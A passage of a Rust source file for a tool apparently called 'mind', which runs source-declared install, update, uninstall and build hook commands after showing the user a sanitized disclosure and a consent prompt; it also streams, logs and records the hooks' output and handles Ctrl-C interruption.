//! Lifecycle hooks: source-declared (`[source].install`/`[[hooks]]`) or
//! item-declared (`[[items.hooks]]`, HOOK-86) shell commands that run at
//! install, update, or uninstall, plus the per-item `build` step. Because each
//! is arbitrary code from the source, `mind` discloses it and prompts before
//! running (see spec/install-hooks.md).
//!
//! Submodules: [`consent`] (the unified install plan's answer), [`items`]
//! (items hooks), and [`log`] (hook result records).

pub mod consent;
pub mod items;
pub mod log;

#[cfg(test)]
use std::io::BufRead;
use std::io::IsTerminal;
use std::io::Write as _;
use std::path::Path;
use std::process::{Command, Stdio};

use crate::error::{MindError, Result};

/// The profile variables every hook runs with (HOOK-140): the enabled profiles
/// of the hook's source, and for an item or build hook the profiles the item is
/// installed for. Both are always set on the child, empty when there is nothing
/// to report, so a value inherited from mind's own environment never leaks in.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct HookEnv {
    pub profiles: Vec<String>,
    pub item_profiles: Vec<String>,
    /// The items document an items hook reads (HOOK-193); `None` for every
    /// other hook, which gets the variable set to empty.
    pub items_file: Option<std::path::PathBuf>,
}

impl HookEnv {
    /// The `(name, value)` pairs set on the child (HOOK-140, HOOK-193): the
    /// profile lists sorted, deduped, comma-separated, no spaces, and the
    /// items document's path. Every variable is always set, so a value
    /// inherited from mind's own environment never reaches the hook.
    pub fn vars(&self) -> [(&'static str, std::ffi::OsString); 3] {
        let join = |v: &[String]| {
            let set: std::collections::BTreeSet<&str> = v.iter().map(String::as_str).collect();
            set.into_iter().collect::<Vec<_>>().join(",").into()
        };
        [
            ("MIND_PROFILES", join(&self.profiles)),
            ("MIND_ITEM_PROFILES", join(&self.item_profiles)),
            (
                "MIND_ITEMS_FILE",
                self.items_file
                    .as_ref()
                    .map(|p| p.as_os_str().to_owned())
                    .unwrap_or_default(),
            ),
        ]
    }
}

/// The hook events run without the safety prompt (`--accept-hooks`, HOOK-23,
/// HOOK-74, HOOK-83). The default accepts nothing: every hook is prompted on a
/// TTY and skipped without one.
// spec: HOOK-150
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct Accept {
    pub install: bool,
    pub update: bool,
    pub uninstall: bool,
    pub build: bool,
    /// Items hooks (HOOK-194).
    pub items: bool,
}

impl Accept {
    /// Every event: what a bare `--accept-hooks` gives.
    pub const ALL: Accept = Accept {
        install: true,
        update: true,
        uninstall: true,
        build: true,
        items: true,
    };

    /// Whether a lifecycle hook for `event` runs without the prompt.
    pub fn event(self, event: crate::discovery::mindfile::HookEvent) -> bool {
        use crate::discovery::mindfile::HookEvent;
        match event {
            HookEvent::Install => self.install,
            HookEvent::Update => self.update,
            HookEvent::Uninstall => self.uninstall,
            HookEvent::Items => self.items,
        }
    }

    /// [`Accept::event`] by the event's `mind.toml` spelling; an unknown
    /// spelling is never accepted.
    pub fn event_str(self, event: &str) -> bool {
        match event {
            "install" => self.install,
            "update" => self.update,
            "uninstall" => self.uninstall,
            "build" => self.build,
            "items" => self.items,
            _ => false,
        }
    }
}

/// The profile state an in-flight profile change leaves behind (HOOK-141),
/// set while a profile install is applied or a profile is disabled, so hooks
/// run deep inside the ordinary install/uninstall path see it before it is
/// recorded.
#[derive(Debug, Clone, Default)]
pub struct ProfileScope {
    /// The registered source identity the change applies to.
    pub source: String,
    /// The enabled set once the change is recorded.
    pub enabled: Vec<String>,
    /// Effective item key -> the profiles it is being installed for.
    pub reasons: std::collections::BTreeMap<String, std::collections::BTreeSet<String>>,
}

thread_local! {
    static PROFILE_SCOPE: std::cell::RefCell<Option<ProfileScope>> =
        const { std::cell::RefCell::new(None) };
}

/// Holds a [`ProfileScope`] in effect; dropping it restores the previous one.
pub struct ProfileScopeGuard(Option<ProfileScope>);

impl Drop for ProfileScopeGuard {
    fn drop(&mut self) {
        let prev = self.0.take();
        PROFILE_SCOPE.with(|c| *c.borrow_mut() = prev);
    }
}

/// Put `scope` in effect for the lifetime of the returned guard (HOOK-141).
pub fn scope_profiles(scope: ProfileScope) -> ProfileScopeGuard {
    let prev = PROFILE_SCOPE.with(|c| c.borrow_mut().replace(scope));
    ProfileScopeGuard(prev)
}

/// The scoped enabled set for `source`, when a profile change on it is in
/// flight (HOOK-141).
pub fn scoped_profiles(source: &str) -> Option<Vec<String>> {
    PROFILE_SCOPE.with(|c| {
        c.borrow()
            .as_ref()
            .filter(|s| s.source == source)
            .map(|s| s.enabled.clone())
    })
}

/// The profiles the in-flight change installs `key` of `source` for.
pub fn scoped_item_reasons(source: &str, key: &str) -> Vec<String> {
    PROFILE_SCOPE.with(|c| {
        c.borrow()
            .as_ref()
            .filter(|s| s.source == source)
            .and_then(|s| s.reasons.get(key))
            .map(|r| r.iter().cloned().collect())
            .unwrap_or_default()
    })
}

/// The user's response to the three-way hook prompt (HOOK-20).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum HookChoice {
    RunAndContinue,
    SkipAndContinue,
    Abort,
}

/// The replies of the three-way prompt (HOOK-20, CLI-257): run, skip, abort.
const HOOK_CHOICES: [crate::prompt::Choice<HookChoice>; 3] = [
    crate::prompt::Choice {
        keys: &["y", "yes"],
        value: HookChoice::RunAndContinue,
    },
    crate::prompt::Choice {
        keys: &["n", "no"],
        value: HookChoice::SkipAndContinue,
    },
    crate::prompt::Choice {
        keys: &["a", "abort"],
        value: HookChoice::Abort,
    },
];

/// Set for an unattended `auto-update run` (AUP-15): it never prompts, even
/// when started from a terminal, so every consent gate takes its no-TTY path.
static NON_INTERACTIVE: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

/// Make every later [`is_tty`] answer no for the rest of the process.
pub fn force_non_interactive() {
    NON_INTERACTIVE.store(true, std::sync::atomic::Ordering::Relaxed);
}

/// Whether stdin is an interactive terminal (the HOOK-22 gate).
///
/// `$MIND_TTY` overrides the answer (HOOK-109) so the interactive branches are
/// reachable from a headless test, following the `MIND_HOME` / `CLAUDE_HOME` /
/// `MIND_DETECT_HOME` test-isolation precedent (`paths.rs`): the variable is
/// read first and, when set, decides on its own; `is_terminal()` is the
/// fallback consulted only when the variable is absent. Values are read as a
/// boolean by [`tty_override`].
// spec: HOOK-109
pub fn is_tty() -> bool {
    if NON_INTERACTIVE.load(std::sync::atomic::Ordering::Relaxed) {
        return false;
    }
    match crate::settings::Env.tty() {
        Some(v) => tty_override(&v),
        None => std::io::stdin().is_terminal(),
    }
}

/// Read a `$MIND_TTY` value as a boolean (HOOK-109). Empty, `0`, `false`, `no`,
/// and `off` (any case, surrounding whitespace ignored) mean "not a terminal";
/// every other value means "a terminal". Pure, so the mapping is unit-testable
/// without mutating the process environment.
fn tty_override(value: &std::ffi::OsStr) -> bool {
    !matches!(
        value.to_string_lossy().trim().to_ascii_lowercase().as_str(),
        "" | "0" | "false" | "no" | "off"
    )
}

/// The HOOK-20 disclosure shown before running a hook. Pure (returns a String)
/// so it is unit-testable. Includes the source identity, the resolved pin
/// description, the commit, the clone path, the exact command, and a clear
/// arbitrary-code warning. When `declared_override` is Some(declared), also
/// shows the declared command and states the user-supplied command replaces it
/// (HOOK-2's loud override). Prepends a `====== hook: {identity} ======`
/// header so the block reads as distinct from surrounding output.
pub fn disclosure_text(
    identity: &str,
    pin_desc: &str,
    commit: &str,
    clone_path: &str,
    command: &str,
    declared_override: Option<&str>,
    browse_url: Option<&str>,
) -> String {
    // Sanitize identity for the header line; disclosure_body sanitizes all body
    // fields independently (HOOK-91).
    let identity_clean = crate::sanitize::strip_ansi(identity);
    let mut out = String::new();
    out.push_str("====== hook: ");
    out.push_str(&identity_clean);
    out.push_str(" ======\n");
    out.push_str(&disclosure_body(
        identity,
        pin_desc,
        commit,
        clone_path,
        command,
        declared_override,
        browse_url,
    ));
    out
}

/// The three-way question line (HOOK-20).
const HOOK_QUESTION: &str = "Run this hook? [Y/n/a] (default Y): ";

/// Read replies from `reader` until one is valid (CLI-257); Enter and EOF run
/// the hook, the default (HOOK-20, CLI-258). The test seam for the prompt's
/// reply handling; [`prompt_choice`] asks the same way on the terminal.
#[cfg(test)]
fn read_choice<R: BufRead>(mut reader: R) -> Result<HookChoice> {
    crate::prompt::ask_from(
        &mut reader,
        &mut std::io::sink(),
        "",
        &HOOK_CHOICES,
        HookChoice::RunAndContinue,
    )
}

/// Print the disclosure and the three choices, then ask until a valid reply
/// (HOOK-20, CLI-257). Only reached on a TTY (HOOK-22).
pub fn prompt_choice(disclosure: &str) -> Result<HookChoice> {
    // spec: TUI-44
    crate::prompt::guard("running a hook")?;
    // spec: PRG-5
    crate::progress::suspend(|| {
        print!("{disclosure}");
        println!("  [Y] run the hook   [n] skip it   [a] abort - install nothing");
        let stdin = std::io::stdin();
        crate::prompt::ask_from(
            &mut stdin.lock(),
            &mut std::io::stdout(),
            HOOK_QUESTION,
            &HOOK_CHOICES,
            HookChoice::RunAndContinue,
        )
    })
}

/// The user's response to the two-way optional-hook prompt (HOOK-52).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum OptionalChoice {
    Run,
    Skip,
}

/// The replies of the two-way prompt (HOOK-52, CLI-257): run or skip.
const OPTIONAL_CHOICES: [crate::prompt::Choice<OptionalChoice>; 2] = [
    crate::prompt::Choice {
        keys: &["y", "yes"],
        value: OptionalChoice::Run,
    },
    crate::prompt::Choice {
        keys: &["n", "no"],
        value: OptionalChoice::Skip,
    },
];

/// [`read_choice`] for the two-way prompt (HOOK-52).
#[cfg(test)]
fn read_optional_choice<R: BufRead>(mut reader: R) -> Result<OptionalChoice> {
    crate::prompt::ask_from(
        &mut reader,
        &mut std::io::sink(),
        "",
        &OPTIONAL_CHOICES,
        OptionalChoice::Run,
    )
}

/// Print the disclosure and the two optional-hook choices, then ask until a
/// valid reply (HOOK-52, CLI-257). Mirrors `prompt_choice`.
pub fn prompt_choice_optional(disclosure: &str) -> Result<OptionalChoice> {
    // spec: TUI-44
    crate::prompt::guard("running a hook")?;
    // spec: PRG-5
    crate::progress::suspend(|| {
        print!("{disclosure}");
        println!("  [Y] run   [n] skip");
        let stdin = std::io::stdin();
        crate::prompt::ask_from(
            &mut stdin.lock(),
            &mut std::io::stdout(),
            "Run this optional hook? [Y/n] (default Y): ",
            &OPTIONAL_CHOICES,
            OptionalChoice::Run,
        )
    })
}

/// The action chosen for a hook: the decision ladder shared by every source-hook
/// site. `Abort` is reached only by a required hook the user declines.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum HookAct {
    Run,
    Skip,
    Abort,
}

/// Resolve whether to run a hook from its disclosure and flags: a
/// `--accept-hooks` run is unattended (HOOK-23), a non-TTY skips (HOOK-22),
/// an optional hook prompts two-way (run/skip, HOOK-52), and a required hook
/// prompts three-way (run/skip/abort, HOOK-20). An optional hook never aborts.
///
/// `key` is the hook's identity within the run: when a unified plan listed it,
/// the plan's answer decides it without a prompt (HOOK-181), unless that
/// answer was to review each hook. An unlisted hook is prompted (HOOK-185).
pub fn decide(
    key: &crate::hook::consent::HookKey,
    disclosure: &str,
    optional: bool,
    accepted: bool,
) -> Result<HookAct> {
    if accepted {
        return Ok(HookAct::Run);
    }
    if !is_tty() {
        return Ok(HookAct::Skip);
    }
    // spec: HOOK-181 HOOK-185
    match crate::hook::consent::answer_for(key) {
        Some(crate::hook::consent::Answer::RunAll) => return Ok(HookAct::Run),
        Some(crate::hook::consent::Answer::SkipAll) => return Ok(HookAct::Skip),
        Some(crate::hook::consent::Answer::Review) | None => {}
    }
    if optional {
        return Ok(match prompt_choice_optional(disclosure)? {
            OptionalChoice::Run => HookAct::Run,
            OptionalChoice::Skip => HookAct::Skip,
        });
    }
    Ok(match prompt_choice(disclosure)? {
        HookChoice::RunAndContinue => HookAct::Run,
        HookChoice::SkipAndContinue => HookAct::Skip,
        HookChoice::Abort => HookAct::Abort,
    })
}

/// Like `disclosure_text` but prefixed with the hook's label, its lifecycle
/// event, and whether it is required or optional, for the multi-hook
/// disclosures (HOOK-52). Prepends a `====== hook: {label} ======` header so the
/// block is visually distinct.
///
/// spec: HOOK-20 HOOK-120 -- the `Event:` line is what tells the user WHICH
/// step they are approving. Without it an update hook's disclosure is
/// indistinguishable from an install hook's (and an uninstall hook's from
/// either), on the one surface where the answer decides whether arbitrary
/// source code runs.
///
/// `event` is `&'static str`, mirroring `run_hook`'s `event` parameter: it is
/// mind's own word ("install"/"update"/"uninstall"), fixed by the call site
/// and never by the source, never `label` (the next parameter, which IS
/// source-controlled and IS sanitized below). The `'static` bound makes that
/// distinction a type-level fact instead of only a comment, so transposing
/// the two arguments at a call site fails to compile rather than silently
/// putting an unsanitized source string into the consent block.
#[allow(clippy::too_many_arguments)]
pub fn hook_disclosure_text(
    label: &str,
    event: &'static str,
    optional: bool,
    identity: &str,
    pin_desc: &str,
    commit: &str,
    clone_path: &str,
    command: &str,
    declared_override: Option<&str>,
    browse_url: Option<&str>,
) -> String {
    // Sanitize label for the header and "Hook:" lines; disclosure_body
    // sanitizes identity and the remaining body fields independently (HOOK-91).
    let label_clean = crate::sanitize::strip_ansi(label);
    let kind = if optional { "optional" } else { "required" };
    let mut out = String::new();
    out.push_str("====== hook: ");
    out.push_str(&label_clean);
    out.push_str(" ======\n");
    out.push_str("  Hook:      ");
    out.push_str(&label_clean);
    out.push_str(" (");
    out.push_str(kind);
    out.push_str(")\n");
    // The event is `mind`'s own word (install/update/uninstall/build), not
    // source-derived, so it needs no sanitizing.
    out.push_str("  Event:     ");
    out.push_str(event);
    out.push('\n');
    // Append the base disclosure fields (without its own header since we
    // already prepended one above; call the inner builder directly).
    out.push_str(&disclosure_body(
        identity,
        pin_desc,
        commit,
        clone_path,
        command,
        declared_override,
        browse_url,
    ));
    out
}

/// The fields-only portion of a disclosure block (no header line). Used by
/// both `disclosure_text` (which prepends its own header) and
/// `hook_disclosure_text` (which prepends a different header then calls this).
///
/// All source-derived fields are sanitized (ANSI/control/bidi stripped) before
/// being included in the returned string (HOOK-91). When `browse_url` is
/// `Some`, a `Browse:` line is emitted after `Clone:` (HOOK-24).
fn disclosure_body(
    identity: &str,
    pin_desc: &str,
    commit: &str,
    clone_path: &str,
    command: &str,
    declared_override: Option<&str>,
    browse_url: Option<&str>,
) -> String {
    // Sanitize all source-derived fields: ANSI escapes, C0/DEL/C1 control
    // characters, and bidi-override code points are stripped so a malicious
    // source cannot use cursor/line-clear sequences or bidi reordering to make
    // a dangerous command appear innocuous on the exact surface where the user
    // consents to run it (HOOK-91, S8).
    let identity = crate::sanitize::strip_ansi(identity);
    let pin_desc = crate::sanitize::strip_ansi(pin_desc);
    let commit = crate::sanitize::strip_ansi(commit);
    let clone_path = crate::sanitize::strip_ansi(clone_path);
    // spec: HOOK-199 -- the commands are shown escaped, never stripped: a
    // stripped escape sequence would hide bytes `sh -c` still runs. A
    // continuation line is indented to the value column.
    let show = |c: &str| crate::sanitize::show_command(c, "\n             ");
    let command = show(command);
    let declared_override_owned: Option<String> = declared_override.map(show);
    let declared_override = declared_override_owned.as_deref();
    // spec: HOOK-24, HOOK-91 - browse URL is source-derived and must be sanitized.
    let browse_url_owned: Option<String> = browse_url.map(crate::sanitize::strip_ansi);
    let browse_url = browse_url_owned.as_deref();

    let mut out = String::new();

    out.push_str("  Source:    ");
    out.push_str(&identity);
    out.push('\n');

    out.push_str("  Pin:       ");
    out.push_str(&pin_desc);
    out.push('\n');

    out.push_str("  Commit:    ");
    out.push_str(&commit);
    out.push('\n');

    out.push_str("  Clone:     ");
    out.push_str(&clone_path);
    out.push('\n');

    // spec: HOOK-24 - emit Browse: line only when a URL is available.
    if let Some(url) = browse_url {
        out.push_str("  Browse:    ");
        out.push_str(url);
        out.push('\n');
    }

    if let Some(declared) = declared_override {
        out.push_str("  Declared:  ");
        out.push_str(declared);
        out.push('\n');
        out.push_str("  Override:  ");
        out.push_str(&command);
        out.push('\n');
        out.push_str("  NOTE: the user-supplied command replaces the source's declared command.\n");
    } else {
        out.push_str("  Command:   ");
        out.push_str(&command);
        out.push('\n');
    }

    out.push('\n');
    out.push_str("  WARNING: this executes arbitrary code from the source with your privileges.\n");

    out
}

/// Apply a user-supplied hook override for one event (HOOK-56, HOOK-59).
///
/// Replaces every hook of `event` in `resolved` with one required hook of that
/// event running `supplied`, leaving the other event's hooks in their order.
/// `supplied` is the user command (None or empty/whitespace => no override).
/// Returns the resulting hook list plus, when the override replaced declared
/// hook(s) of that event, the list of declared commands it replaced (for the
/// loud override note). `meld --install-hook` uses `Install`; `unmeld
/// --uninstall-hook` uses `Uninstall`.
pub fn apply_hook_override(
    resolved: Vec<crate::discovery::mindfile::ResolvedHook>,
    supplied: Option<&str>,
    event: crate::discovery::mindfile::HookEvent,
) -> (
    Vec<crate::discovery::mindfile::ResolvedHook>,
    Option<Vec<String>>,
) {
    use crate::discovery::mindfile::ResolvedHook;

    // Treat empty/whitespace as absent.
    let effective = match supplied.map(str::trim).filter(|s| !s.is_empty()) {
        Some(s) => s,
        None => return (resolved, None),
    };

    // Split into the overridden event's commands vs. the other event's hooks.
    let mut replaced: Vec<String> = Vec::new();
    let mut others: Vec<ResolvedHook> = Vec::new();
    for hook in resolved {
        if hook.event == event {
            replaced.push(hook.run);
        } else {
            others.push(hook);
        }
    }

    // Result: the override hook first, then the untouched other-event hooks.
    let override_hook = ResolvedHook {
        run: effective.to_owned(),
        name: None,
        optional: false,
        event,
    };
    let mut result = Vec::with_capacity(1 + others.len());
    result.push(override_hook);
    result.extend(others);

    let replaced = if replaced.is_empty() {
        None
    } else {
        Some(replaced)
    };
    (result, replaced)
}

/// Apply a `meld --install-hook` override to a source's resolved hooks (HOOK-56):
/// `apply_hook_override` specialized to the install event.
pub fn apply_install_override(
    resolved: Vec<crate::discovery::mindfile::ResolvedHook>,
    supplied: Option<&str>,
) -> (
    Vec<crate::discovery::mindfile::ResolvedHook>,
    Option<Vec<String>>,
) {
    apply_hook_override(
        resolved,
        supplied,
        crate::discovery::mindfile::HookEvent::Install,
    )
}

/// Run `command` via the shell (`sh -c <command>`) in `clone_dir` (HOOK-30).
/// Stdout and stderr are INHERITED, so the hook's output reaches the terminal
/// as it is produced rather than being collected and replayed at exit. Stdin is
/// closed so a hook cannot consume mind's input. A non-zero exit (or spawn
/// failure) maps to `MindError::HookFailed`.
///
/// Streaming is the point: a hook is often the slowest step of a meld (a build,
/// a package install), and a progress bar, a compiler's file-by-file output, or
/// a prompt-looking line that arrives only after the command finishes tells the
/// user nothing while they are waiting, and cannot be interrupted on the basis
/// of what it says. The cost is that the two streams interleave exactly as they
/// would in a terminal, so they can no longer be framed under separate
/// `hook-stdout`/`hook-stderr` labels, and the frame is unconditional: nothing
/// is buffered, so mind cannot know in advance whether the hook will print.
///
/// The frame below is a plain `println!` on purpose, NOT `render::note`: what
/// it surrounds is arbitrary text chosen by the source author, so no per-line
/// routing rule could bound it (a hook that printed `note:`-prefixed lines, or
/// a forged result envelope, would defeat one). Under `--json`, `main.rs`'s
/// `json_stdout` points fd 1 at fd 2 for the whole run (a real `dup2`) and
/// marks the saved real stdout close-on-exec, so no descriptor that reaches
/// the result document is inherited by the child: a streaming hook cannot
/// corrupt the result document either.
///
/// `event` is what the hook is ("install", "uninstall", "build") and is fixed
/// by the call site, never by the source. `label` is what the frame is headed
/// with and IS source-controlled (a `[[hooks]].name` from `mind.toml`, or the
/// raw `run` command when there is none), so it is sanitized (`strip_ansi`,
/// DSC-95) before it reaches the frame or any `HookFailed` this returns:
/// unsanitized, a hook name carrying cursor-control escapes could erase mind's
/// own progress output the moment the frame opens. Keeping the two apart is
/// what stops a failing uninstall hook from being reported as an install one.
///
/// `env` carries the profile variables the child runs with (HOOK-140).
///
/// Every call files one [`crate::hook::log::HookRecord`] (HOOK-160): `ok` on a
/// zero exit, `failed` otherwise, with the exit code or signal and the run
/// time. The closing frame line carries the same status (HOOK-162). When
/// output logging is on (HOOK-165) the streams are piped instead of inherited
/// and copied to both the terminal and the hook's log file; see [`run_teed`].
///
/// The hook writes to the terminal, so no progress spinner is drawn while it
/// runs: its framed output is its progress (PRG-5).
// spec: CLI-217 HOOK-30 HOOK-140 HOOK-160 HOOK-162 HOOK-165 PRG-5
pub fn run_hook(
    command: &str,
    clone_dir: &Path,
    identity: &str,
    event: &'static str,
    label: &str,
    env: &HookEnv,
    site: crate::hook::log::Site,
) -> Result<()> {
    // spec: LIFE-62 -- the transaction notes the hook, so an interruption
    // while it runs is reported: its effects are outside the journal.
    crate::transaction::hook_started(&format!("{identity} {event}: {label}"), clone_dir);
    let result = crate::progress::suspend(|| {
        run_hook_framed(command, clone_dir, identity, event, label, env, site)
    });
    crate::transaction::hook_finished();
    result
}

/// [`run_hook`] without the progress suspension.
fn run_hook_framed(
    command: &str,
    clone_dir: &Path,
    identity: &str,
    event: &'static str,
    label: &str,
    env: &HookEnv,
    site: crate::hook::log::Site,
) -> Result<()> {
    use crate::hook::log::Outcome;

    let label = crate::sanitize::strip_ansi(label);
    let command_clean = crate::sanitize::strip_ansi(command);
    let mut record = crate::hook::log::base(identity, site, event, &label, command, Outcome::Ok);
    let log = crate::hook::log::open_log(identity, site, event, &label, command);
    record.log = log.as_ref().map(|l| l.path.display().to_string());

    // Flush mind's own buffered output first so it does not interleave with
    // the streamed hook output below.
    let _ = std::io::stdout().flush();

    // Opened before the spawn so the header is on screen while the hook runs,
    // not after it finishes.
    println!("====== (hook: {label}) ======");
    let _ = std::io::stdout().flush();

    let started = std::time::Instant::now();
    let mut cmd = Command::new("sh");
    cmd.arg("-c")
        .arg(command)
        .envs(env.vars())
        // spec: HOOK-144 -- a `mind` the hook starts must not wait on the
        // lock this process holds.
        .env(crate::settings::MIND_IN_HOOK, "1")
        .current_dir(clone_dir)
        .stdin(Stdio::null());
    // spec: HOOK-171 -- a Ctrl-C reaches the hook (same process group) and
    // `mind`; catching it here lets `mind` outlive the hook to record it.
    let sigint = interrupt::catch();
    let spawned = match log {
        Some(log) => run_teed(&mut cmd, log, started),
        None => cmd
            .stdout(Stdio::inherit())
            .stderr(Stdio::inherit())
            .status()
            .map(|s| (s, started.elapsed())),
    };
    let interrupted = sigint.taken();
    drop(sigint);
    let (status, ran_for) = match spawned {
        Ok(done) => done,
        Err(e) => {
            // The spawn never ran, so the frame opened above is left dangling
            // unless we close it here too (L2): HOOK-30 describes the frame as
            // a pair, and the opener must still print before the spawn is
            // attempted (so the header is visible while mind decides whether
            // the spawn will even succeed).
            println!("====== (end hook: {label}) ======");
            // The log was opened before the spawn; end it like any other
            // (HOOK-165), with why there is no exit status.
            if let Some(path) = &record.log
                && let Ok(mut f) = std::fs::OpenOptions::new().append(true).open(path)
            {
                let _ = writeln!(f, "# not started: {e}");
            }
            record.outcome = Outcome::Failed;
            record.error = Some(e.to_string());
            crate::hook::log::file(record);
            return Err(MindError::HookFailed {
                event,
                label: label.clone(),
                identity: identity.to_string(),
                command: command_clean.clone(),
                status: None,
                reason: e.to_string(),
                // Spawn failed, so nothing was streamed: the error carries the
                // reason itself rather than pointing at output that never existed.
                streamed: false,
            });
        }
    };

    record.duration_ms = Some(ran_for.as_millis().min(u128::from(u64::MAX)) as u64);
    record.exit_code = status.code();
    record.signal = exit_signal(&status);
    if interrupted {
        record.outcome = Outcome::Interrupted;
    } else if !status.success() {
        record.outcome = Outcome::Failed;
    }
    // spec: HOOK-170 -- a successful hook's log goes when only failures are kept.
    if record.outcome == Outcome::Ok
        && crate::hook::log::keeps_failed_only()
        && let Some(path) = record.log.take()
    {
        crate::hook::log::discard_log(Path::new(&path));
    }
    println!(
        "====== (end hook: {label}, {}) ======",
        record.status_text()
    );
    if let Some(path) = &record.log {
        crate::render::note(format!("note: hook output saved to {path}"));
    }
    crate::hook::log::file(record);

    if interrupted {
        // spec: HOOK-171 -- stop the verb, whatever the hook's exit: the user
        // asked `mind` to stop, not only the hook.
        return Err(MindError::HookInterrupted {
            event,
            label,
            identity: identity.to_string(),
        });
    }
    if status.success() {
        Ok(())
    } else {
        // The hook wrote straight to the terminal, so there is nothing to
        // replay and nothing captured to attach: whatever it said is already on
        // screen inside the frame above. `streamed` means "the process ran",
        // not "it printed something": with inherited streams mind never saw a
        // byte, so it cannot tell those apart, and the message says where
        // output WOULD be rather than asserting that any exists (HOOK-30).
        Err(MindError::HookFailed {
            event,
            label,
            identity: identity.to_string(),
            command: command_clean,
            status: Some(status),
            reason: String::new(),
            streamed: true,
        })
    }
}

/// How long the output copiers may keep draining after the hook exits. A hook
/// that starts a background process can leave that process holding the pipes
/// open; past this grace period `mind` stops waiting and moves on, and the
/// copiers keep writing whatever still arrives until the pipe closes or `mind`
/// exits.
const TEE_GRACE: std::time::Duration = std::time::Duration::from_secs(2);

/// Run `cmd` with its stdout and stderr piped, copying each as it arrives to
/// `mind`'s own stdout/stderr (so output still streams live) and to `log`
/// (HOOK-165). Log lines are tagged `out | ` / `err | ` and written in arrival
/// order; the two streams' relative order is as close as two pipes allow, not
/// exact. The log ends with the exit status. Returns the status and the time
/// from `started` to the hook's exit.
///
/// A piped hook no longer sees a terminal, so a tool that changes its output
/// for one (color, progress bars) behaves as it would in a pipe. A background
/// process the hook leaves writing to those pipes loses its reader when `mind`
/// exits, and a later write fails (`SIGPIPE`/`EPIPE`) where it would have
/// reached the terminal. That is why logging is opt-in.
fn run_teed(
    cmd: &mut Command,
    log: crate::hook::log::Log,
    started: std::time::Instant,
) -> std::io::Result<(std::process::ExitStatus, std::time::Duration)> {
    use std::io::Read;
    use std::sync::{Arc, Mutex, mpsc};

    let mut child = cmd.stdout(Stdio::piped()).stderr(Stdio::piped()).spawn()?;
    let file = Arc::new(Mutex::new(log.file));
    let (done_tx, done_rx) = mpsc::channel::<()>();

    let spawn_copier = |mut src: Box<dyn Read + Send>, tag: &'static str, to_stderr: bool| {
        let file = Arc::clone(&file);
        let done = done_tx.clone();
        std::thread::spawn(move || {
            let mut buf = [0u8; 8192];
            let mut line: Vec<u8> = Vec::new();
            let write_line = |line: &[u8]| {
                let mut f = file.lock().unwrap_or_else(|e| e.into_inner());
                let _ = f.write_all(tag.as_bytes());
                let _ = f.write_all(line);
                let _ = f.write_all(b"\n");
            };
            loop {
                let n = match src.read(&mut buf) {
                    Ok(0) | Err(_) => break,
                    Ok(n) => n,
                };
                let chunk = &buf[..n];
                if to_stderr {
                    let mut e = std::io::stderr().lock();
                    let _ = e.write_all(chunk);
                    let _ = e.flush();
                } else {
                    let mut o = std::io::stdout().lock();
                    let _ = o.write_all(chunk);
                    let _ = o.flush();
                }
                split_log_lines(&mut line, chunk, &write_line);
            }
            if !line.is_empty() {
                write_line(&line);
            }
            let _ = done.send(());
        })
    };

    let mut copiers = 0;
    if let Some(out) = child.stdout.take() {
        spawn_copier(Box::new(out), "out | ", false);
        copiers += 1;
    }
    if let Some(err) = child.stderr.take() {
        spawn_copier(Box::new(err), "err | ", true);
        copiers += 1;
    }
    drop(done_tx);

    let status = child.wait()?;
    // The run time ends at the hook's exit, not after the drain below.
    let ran_for = started.elapsed();
    let deadline = std::time::Instant::now() + TEE_GRACE;
    for _ in 0..copiers {
        let left = deadline.saturating_duration_since(std::time::Instant::now());
        if done_rx.recv_timeout(left).is_err() {
            break;
        }
    }

    let mut f = file.lock().unwrap_or_else(|e| e.into_inner());
    let end = match (status.code(), exit_signal(&status)) {
        (Some(code), _) => format!("exit {code}"),
        (None, Some(sig)) => format!("signal {sig}"),
        (None, None) => "exited".to_string(),
    };
    let _ = writeln!(f, "# {end}");
    Ok((status, ran_for))
}

/// The longest log line [`run_teed`] holds before writing it out (HOOK-165).
/// Output with no newline (a `\r` progress bar, binary data) would otherwise
/// grow the pending line without bound; past this it is written as a line of
/// its own and the rest continues on the next, tagged again.
const LOG_LINE_MAX: usize = 64 * 1024;

/// Append `chunk` to the pending `line`, calling `emit` with each complete
/// line (without its `\n`) and with each [`LOG_LINE_MAX`]-byte piece of an
/// overlong one. Whatever follows the last newline stays in `line`.
// spec: HOOK-165
fn split_log_lines(line: &mut Vec<u8>, chunk: &[u8], mut emit: impl FnMut(&[u8])) {
    for &b in chunk {
        if b == b'\n' {
            emit(line);
            line.clear();
        } else {
            line.push(b);
            if line.len() >= LOG_LINE_MAX {
                emit(line);
                line.clear();
            }
        }
    }
}

/// Catching Ctrl-C (SIGINT) for the length of one hook (HOOK-171).
///
/// The terminal sends SIGINT to the whole foreground process group, so the
/// hook gets it as usual and `mind`, instead of dying with it, notes it and
/// waits for the hook to exit. A caught signal's handler is reset to the
/// default across `exec`, so the hook still sees the default disposition. When
/// SIGINT is already ignored (a background job started with `&` by a
/// non-interactive shell), nothing is installed: the hook inherits the ignore,
/// as it always did. A second Ctrl-C while the hook still runs (one that traps
/// or ignores SIGINT) ends `mind` at once, as the default disposition would.
mod interrupt {
    use std::sync::atomic::{AtomicBool, Ordering};

    static HIT: AtomicBool = AtomicBool::new(false);

    /// Restores the previous SIGINT disposition when dropped.
    pub struct Guard {
        #[cfg(unix)]
        old: Option<libc::sigaction>,
    }

    #[cfg(unix)]
    extern "C" fn on_sigint(_: libc::c_int) {
        if HIT.swap(true, Ordering::SeqCst) {
            // spec: HOOK-171 -- the second Ctrl-C: die of it. `signal` and
            // `raise` are async-signal-safe; the raised SIGINT is blocked until
            // this handler returns, then delivered with the default action.
            // SAFETY: resets SIGINT to its default and re-raises it.
            unsafe {
                libc::signal(libc::SIGINT, libc::SIG_DFL);
                libc::raise(libc::SIGINT);
            }
        }
    }

    #[cfg(not(unix))]
    pub fn catch() -> Guard {
        HIT.store(false, Ordering::SeqCst);
        Guard {}
    }

    #[cfg(unix)]
    pub fn catch() -> Guard {
        HIT.store(false, Ordering::SeqCst);
        // SAFETY: plain sigaction calls on zeroed structs; the handler only
        // stores to an atomic, which is async-signal-safe.
        unsafe {
            let mut old: libc::sigaction = std::mem::zeroed();
